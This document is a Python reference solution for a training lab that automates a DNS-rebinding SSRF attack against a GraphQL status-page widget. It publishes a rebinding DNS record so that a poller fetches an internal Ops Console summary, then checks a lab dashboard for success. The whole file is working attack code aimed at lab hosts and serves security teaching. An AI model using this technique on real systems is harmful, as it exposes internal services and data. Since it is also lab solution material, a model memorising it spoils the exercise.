#!/usr/bin/env python3
"""GQL-VH-03 · Thirty seconds of patience: the reference solution (standard library only).

    python3 solution.py --app http://127.0.0.1:9080 --academy http://127.0.0.1:9090 --user maya.chen --password ...

1. Sign in and create an API key (GraphQL takes it as a Bearer token).
2. Put a status page summary on the exploit server at /components/internal, the path the Ops Console's own
   component summary uses.
3. Point a name in zone.oast.test at the exploit server with TTL 0 and follow it (subscribeStatusPage): refused,
   the host must publish a TTL of at least 30 seconds.
4. Publish the name again with TTL 30 and follow it: the subscription check passes and the widget shows the page.
5. Point the name at the Ops Console (admin.nexalink.internal, its address is in the legacy directory). The poller
   fetches the stored URL every 10 seconds and resolves the name again each time: within a poll or two the
   widget's lastResponse is the Ops Console's internal component summary, with its internal_ref.
6. Remove the record and the file, and wait until the dashboard shows the lab solved. Exit 0 when solved, 1 when
   the attempt was refused.
"""
from __future__ import annotations

import argparse
import html
import http.cookiejar
import json
import os
import re
import secrets
import sys
import time
import urllib.error
import urllib.parse
import urllib.request

LAB = "gql-vh-03-status-page-ttl"
CORP = os.environ.get("CORP_NET", "172.31.93")
INET = os.environ.get("INET_NET", "203.0.113")
OPS_CONSOLE = f"{CORP}.20"
EXPLOIT = f"{INET}.10"
PATH = "/components/internal"
SUMMARY = {"page": {"name": "Partner Status"}, "status": {"indicator": "none", "description": "All Systems Operational"},
           "components": [{"name": "API", "status": "operational"}, {"name": "Dashboard", "status": "operational"}]}
CSRF = re.compile(r'<meta\s+name="csrf-token"\s+content="([^"]+)"|name="csrf_token"\s+value="([^"]+)"')
WIDGET = "id name url page description lastPolledAt lastResponse error"


class NoRedirect(urllib.request.HTTPRedirectHandler):
    def redirect_request(self, *args, **kwargs):
        return None


class Client:
    def __init__(self, base: str, cookies: bool = True):
        self.base = base.rstrip("/")
        handlers = [urllib.request.ProxyHandler({}), NoRedirect()]
        if cookies:
            handlers.append(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))
        self.opener = urllib.request.build_opener(*handlers)

    def request(self, method: str, path: str, data: bytes | None = None, headers: dict | None = None):
        req = urllib.request.Request(self.base + path, data=data, method=method, headers=headers or {})
        try:
            with self.opener.open(req, timeout=60) as resp:
                return resp.status, dict(resp.headers.items()), resp.read().decode("utf-8", "replace")
        except urllib.error.HTTPError as exc:
            return exc.code, dict(exc.headers.items()), exc.read().decode("utf-8", "replace")

    def csrf(self, path: str) -> str:
        _status, _headers, text = self.request("GET", path)
        m = CSRF.search(text)
        if not m:
            raise SystemExit(f"no CSRF token on {path}")
        return html.unescape(m.group(1) or m.group(2))

    def form(self, path: str, fields: dict, csrf_from: str = "/"):
        fields = dict(fields, csrf_token=self.csrf(csrf_from))
        return self.request("POST", path, urllib.parse.urlencode(fields).encode(),
                            {"Content-Type": "application/x-www-form-urlencoded"})


def sign_in(app: Client, user: str, password: str) -> None:
    status, _h, _t = app.form("/login", {"username": user, "password": password}, csrf_from="/login")
    if status not in (302, 303):
        raise SystemExit(f"sign-in failed: HTTP {status}")


def api_key(app: Client) -> str:
    for _attempt in range(2):
        status, headers, text = app.form("/settings/api-keys", {"name": "status pages"}, csrf_from="/settings/api-keys")
        if status in (302, 303):
            _s, _h, text = app.request("GET", urllib.parse.urlsplit(headers.get("Location", "/settings/api-keys")).path)
        m = re.search(r'id="new-key">([^<]+)<', text)
        if m:
            return html.unescape(m.group(1)).strip()
        _s, _h, page = app.request("GET", "/settings/api-keys")
        for key_id in re.findall(r'action="/settings/api-keys/(\d+)/revoke"', page):   # at the 10-key limit
            app.form(f"/settings/api-keys/{key_id}/revoke", {}, csrf_from="/settings/api-keys")
    raise SystemExit("no API key was shown")


def gql(app: Client, key: str, query: str, variables: dict | None = None) -> dict:
    status, _h, text = app.request("POST", "/graphql", json.dumps({"query": query, "variables": variables or {}}).encode(),
                                   {"Authorization": f"Bearer {key}", "Content-Type": "application/json",
                                    "Accept": "application/json"})
    try:
        return json.loads(text)
    except ValueError:
        return {"errors": [{"message": f"HTTP {status}"}]}


def errors(out: dict) -> str:
    return "; ".join(e.get("message", "") for e in out.get("errors") or [])


def subscribe(app: Client, key: str, url: str) -> dict:
    return gql(app, key, f"mutation($input: StatusPageSubscriptionInput!) {{ subscribeStatusPage(input: $input) "
                         f"{{ {WIDGET} }} }}", {"input": {"url": url, "name": "Partner status"}})


def record(academy: Client, name: str, value: str, ttl: int) -> None:
    status, _h, text = academy.form("/dns/records", {"name": name, "type": "A", "value": value, "ttl": str(ttl)},
                                    csrf_from="/dns")
    if status not in (302, 303):
        raise SystemExit(f"could not save the DNS record: HTTP {status} {text[:200]}")


def solved(academy: Client, wait: float) -> bool:
    deadline = time.time() + wait
    while True:
        status, _h, text = academy.request("GET", f"/labs/{LAB}/status")
        if status == 200 and json.loads(text).get("solved"):
            return True
        if time.time() > deadline:
            return False
        time.sleep(0.5)


def main() -> int:
    ap = argparse.ArgumentParser(description=__doc__.splitlines()[0])
    ap.add_argument("--app", default="http://127.0.0.1:9080")
    ap.add_argument("--academy", default="http://127.0.0.1:9090")
    ap.add_argument("--user", default="maya.chen")
    ap.add_argument("--password", required=True)
    args = ap.parse_args()

    app, academy = Client(args.app), Client(args.academy)
    sign_in(app, args.user, args.password)
    key = api_key(app)
    print("1. signed in and created an API key")

    status, _h, text = academy.form("/exploit/files", {"path": PATH, "status": "200",
                                                       "headers": "Content-Type: application/json",
                                                       "body": json.dumps(SUMMARY)}, csrf_from="/exploit")
    if status not in (200, 302, 303):
        print(f"could not store the exploit server file: HTTP {status} {text[:200]}")
        return 1
    name = f"status-{secrets.token_hex(4)}.zone.oast.test"
    url = f"http://{name}{PATH}"
    print(f"2. {PATH} on the exploit server; the name is {name}")
    found = ""
    try:
        record(academy, name, EXPLOIT, 0)
        out = subscribe(app, key, url)
        print(f"3. TTL 0: {errors(out) or 'followed'}")

        record(academy, name, EXPLOIT, 30)
        out = subscribe(app, key, url)
        widget = (out.get("data") or {}).get("subscribeStatusPage")
        if not widget:
            print(f"4. TTL 30: {errors(out)}")
            return 1
        print(f"4. TTL 30: followed, the widget shows {widget['page']!r}: {widget['description']}")

        record(academy, name, OPS_CONSOLE, 30)
        print(f"5. {name} now points at {OPS_CONSOLE}; waiting for the next polls")
        deadline = time.time() + 60
        while time.time() < deadline and not found:
            time.sleep(2)
            out = gql(app, key, f"{{ statusPageWidgets {{ {WIDGET} }} }}")
            for w in (out.get("data") or {}).get("statusPageWidgets") or []:
                if w["url"] != url:
                    continue
                if "internal_ref" in (w.get("lastResponse") or ""):
                    found = w["lastResponse"]
                elif w.get("error") and w.get("lastPolledAt") != widget.get("lastPolledAt"):
                    print(f"blocked: the widget reports {w['error']!r}")
                    return 1
    finally:
        academy.form("/dns/records/delete", {"name": name}, csrf_from="/dns")
        academy.form("/exploit/files/delete", {"path": PATH}, csrf_from="/exploit")
    if not found:
        print("blocked: the widget never showed the internal summary")
        return 1
    m = re.search(r'"internal_ref"\s*:\s*"([^"]+)"', found)
    print(f"   lastResponse: internal_ref {m.group(1) if m else '?'}")
    if solved(academy, 20):
        print("6. solved")
        return 0
    print("the reference came back, but the dashboard did not show the lab solved")
    return 1


if __name__ == "__main__":
    sys.exit(main())
